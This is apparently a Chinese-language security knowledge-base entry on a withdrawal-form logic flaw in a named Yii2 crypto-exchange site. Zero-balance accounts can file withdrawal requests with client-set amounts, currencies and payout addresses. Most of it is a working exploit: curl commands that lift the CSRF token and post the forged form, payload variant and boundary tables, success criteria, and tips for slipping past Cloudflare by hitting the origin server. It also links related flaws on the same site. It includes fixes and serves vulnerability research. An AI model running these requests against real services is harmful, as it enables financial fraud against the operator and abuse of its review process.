# Yii2 换汇站 /withdrawal 提现表单：零余额绕过 + 到账金额/币种/收款地址客户端可控（WithdrawalForm 业务逻辑缺陷）

## 0. 一句话

用户中心提现表单 `POST /withdrawal` 的 `WithdrawalForm` 只做「`0 ≤ give_amount ≤ 余额`」的闭区间校验，`give_amount=0` 落在区间内直接通过，因此**余额为 0 的账户也能无限创建提现单**；同时 `receive_amount`、`receive_currency_id`、`recipient_address`、`rate` 全部由客户端提交并原样落库，服务端不按汇率重算、不做币种白名单，可造出「扣款 0 / 到账 999999 / 地址为攻击者」的提现申请，直接进入运营审核队列。

## 1. 前置条件

- 一个普通注册用户会话（该类 Yii2 换汇站注册通常无需邮箱验证，注册后 302 直接登录）。余额为 0 即可，**不需要任何充值**。
- 会话 Cookie：`advanced-site`、`language`、`_csrf-site`（可直接复用已保存的 cookie jar / session pickle）。
- `curl -sk --noproxy '*'` 直连，串行 ≥2s；Cloudflare 前置时如被质询可 `--resolve <域名>:443:<源站IP>` 固定源站。
- 只操作自建账号，只建单不推进资金；验证完在业务侧留台账便于复核。

## 2. 基线：确认余额为 0 与隐藏字段

```bash
H='https://<换汇站>'; J=cj.txt
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -c $J -b $J "$H/withdrawal" -o wd.html -D wd.hdr
grep -oE 'data-current-balance="[^"]*"|data-course="[^"]*"' wd.html
grep -oE 'name="WithdrawalForm\[(rate|receive_currency_id)\]" value="[^"]*"' wd.html
grep -oE '<meta name="csrf-token" content="[^"]*"' wd.html
```

期望（余额 0 账户）：
- `data-current-balance="0"`、`data-course="0.24"`
- `<input type="hidden" name="WithdrawalForm[rate]" value="0.24">`
- `<input type="hidden" name="WithdrawalForm[receive_currency_id]" value="7">`
- 「Мои заявки」区域显示 `Записей не найдено`

从 `<meta name="csrf-token">` 取 `CSRF`，同时带上 `_csrf-site` Cookie。

## 3. 核心 PoC：零余额 + 到账 999999

```bash
CSRF=$(grep -oE '<meta name="csrf-token" content="[^"]*"' wd.html | sed 's/.*content="//;s/"$//')

curl -sk --noproxy '*' -A "$UA" -b $J -c $J -D - -o /dev/null \
  -X POST "$H/withdrawal" \
  -e "$H/withdrawal" \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode "WithdrawalForm[rate]=0.24" \
  --data-urlencode "WithdrawalForm[receive_currency_id]=7" \
  --data-urlencode "WithdrawalForm[give_amount]=0" \
  --data-urlencode "WithdrawalForm[receive_amount]=999999" \
  --data-urlencode "WithdrawalForm[recipient_address]=bc1qwdtest000000000000000000000000000" \
  --data-urlencode "WithdrawalForm[email]=<自建账号邮箱>" \
  --data-urlencode "WithdrawalForm[checkbox_rules]=1"
# 期望：HTTP/1.1 302 Found
#       Location: https://<换汇站>/withdrawal
#       Content-Length: 0（无任何 help-block 错误）
```

回读落库：

```bash
curl -sk --noproxy '*' -A "$UA" -b $J "$H/withdrawal" -o after.html
# 「Мои заявки」表格新增行逐字：
# 12/11/2026 | 0 USD | 999999 USD | bc1qwdtest000000000000000000000000000 | Новая
```

`Новая` = 待运营处理。**提现单不生成 `/order/{token}`、无用户侧详情页、无用户侧状态变更入口**，所以判据只能靠这张列表回读。

## 4. 变体：确认「服务端不重算」

| 变体 | 请求要点 | 落库结果 |
|---|---|---|
| rate 不参与计算 | `rate=0.24` / `rate=999999` 各配 `receive_amount=100` | 两次均落 `100 USD`，完全一致 ⇒ rate 纯前端展示 |
| 币种无白名单 | `receive_currency_id=6` | 落 `999999 BTC` |
| | `receive_currency_id=80` | 落 `777777 USDT` |
| | `receive_currency_id=999` / `-1` | 均 302 建单，落 `4242` 无单位 |
| 金额无上下限 | `receive_amount=999999999999999999999` | 落 `1.0E+21 USD` |
| | `receive_amount=-500` | 302 建单，落 `-500 USD` |
| 地址无格式校验 | `recipient_address=` 255 个 `X` | 302 建单，落完整 255 字符地址 |

## 5. give_amount 边界矩阵（定位校验写法）

| 取值 | 结果 |
|---|---|
| `0`、`0.00`、`0e999`、`0.0e0`、`-0`、`-0.0` | 全部 302 建单成功 |
| `-1`、`-0.5`、`-1e-9` | 200「Нельзя вывести сумму меньше 0」 |
| `1e-9` | 200「Нельзя вывести больше имеющегося баланса: 0」 |
| 空值 `""` | 200「Необходимо заполнить «Сколько отдаю»」 |
| `"0"`、`" 0 "`、`+ -0`、`0x0`、`1 000`、`1,000` | 200「Значение «Сколько отдаю» должно быть числом」 |

结论：校验逻辑就是 `value < 0 拒绝` + `value > balance 拒绝`，`0` 是唯一可绕过的取值——不是校验器整体失效，而是**边界比较写错（应为 `value <= 0` 拒绝）**。

## 6. 判据（成功 / 阴性）

- **命中**：POST 返回 `302` + `Location: /withdrawal` + 响应体为空且**无 help-block 错误**；随后 `GET /withdrawal` 的「Мои заявки」新增一行，扣款列 `0 USD`、到账列等于提交值、地址等于提交值、状态 `Новая`。
- **阴性**：返回 `200` 且页面出现 `help-block` 错误（余额不足 / 金额小于 0 / 必须是数字）；或 302 但列表无新增行。
- **负控**：`give_amount=-1` 必须被拒（若连它都通过，说明校验器整体没跑，属于另一类问题）。

## 7. 失败时的常见原因

1. `_csrf-site` 与 Cookie 不同会话 → 400 / 419，或跳回表单。CSRF 要从同一会话的页面 meta 现取。
2. 只带 `_csrf-site` Cookie 不带表单字段 `_csrf-site`（或反之）→ Yii2 CSRF 校验失败。
3. 用了浏览器里 `disabled` 的隐藏字段而非真实提交名：字段名必须精确为 `WithdrawalForm[...]`。
4. 账号余额 ≠ 0 时，`give_amount=0` 仍会成功但不是"零余额"证据；先记录 `data-current-balance="0"` 做基线。
5. 提交 `give_amount=""`、`"0"`（字符串带引号）、`0x0`、带千分位 → 被"必须是数字"拦掉，误判为不可利用。要用裸的数值 `0` / `0.00` / `0e999`。
6. 走平台 mitm 代理导致响应被改写或 TLS EOF（假阴性）→ 用 `--noproxy '*'`，必要时 `--resolve` 直连源站。
7. Cloudflare 质询：换 UA（完整 Chrome）、降频、必要时直连源站 IP。

## 8. 影响与修复

- 影响：任意零余额注册用户可无限量创建提现申请，金额（到账额）、币种、收款地址全由客户端决定，并直接进入运营人工审核队列；若运营按单打款即造成真实资金损失（社工/内鬼/审核疏漏单点失效）。同时可作为订单库/提现库的写入污染面（垃圾单耗尽审核资源）。
- 修复：
  1. `give_amount` 用 `value > 0` 强制正数（拒绝 0，含 `-0`、`0e999` 等数值 0 变体）；余额比较用服务端会话内的账户余额，且比较前统一数值化。
  2. `receive_amount` 必须由服务端按 `rate` 与币种对重算，忽略客户端值；`rate` 不下发/不采信。
  3. `receive_currency_id` 服务端白名单校验并与提现通道匹配。
  4. `recipient_address` 按币种做地址格式/长度校验，并考虑地址簿绑定与二次确认。
  5. 提现单加幂等/频率限制与提交审计。

## 9. 边界 / 否定结论（省时）

- `/withdrawal` 匿名访问 → 302 到 `/login`（该页有会话鉴权），必须先注册/登录。
- mass assignment 注入 `status` / `status=paid` / `id` / `user_id` / `course` / `created_at` 均返回 302，但回显与列表中这些额外属性被丢弃，未覆盖 → 不要在这条线上继续试字段覆盖。
- 提现单没有 `/order/{token}` 形态的详情页，也没有用户侧状态变更入口，不能像换汇订单那样用 i-paid 推进状态。
- `receive_amount` 虽可任意（含负数/科学计数），但最终是否打款取决于运营审核——本条的危害是"可控提现申请进入审核队列"，不是"自动到账"。

## 10. 关联

- 同站换汇订单零鉴权改状态：kb#28263（`/exchanger/steps/i-paid`、`remove`）。
- 同站建单最小额绕过：kb#28260（`/exchanger/steps/save-bid`）。
- 同站 Cloudflare 源站直连：kb#28247；源站 22/3306 暴露：kb#28248。
- 检索词：24xbtc、Yii2、withdrawal、WithdrawalForm、give_amount、receive_amount、receive_currency_id、recipient_address、零余额、提现、business-logic、обменник、资金下发。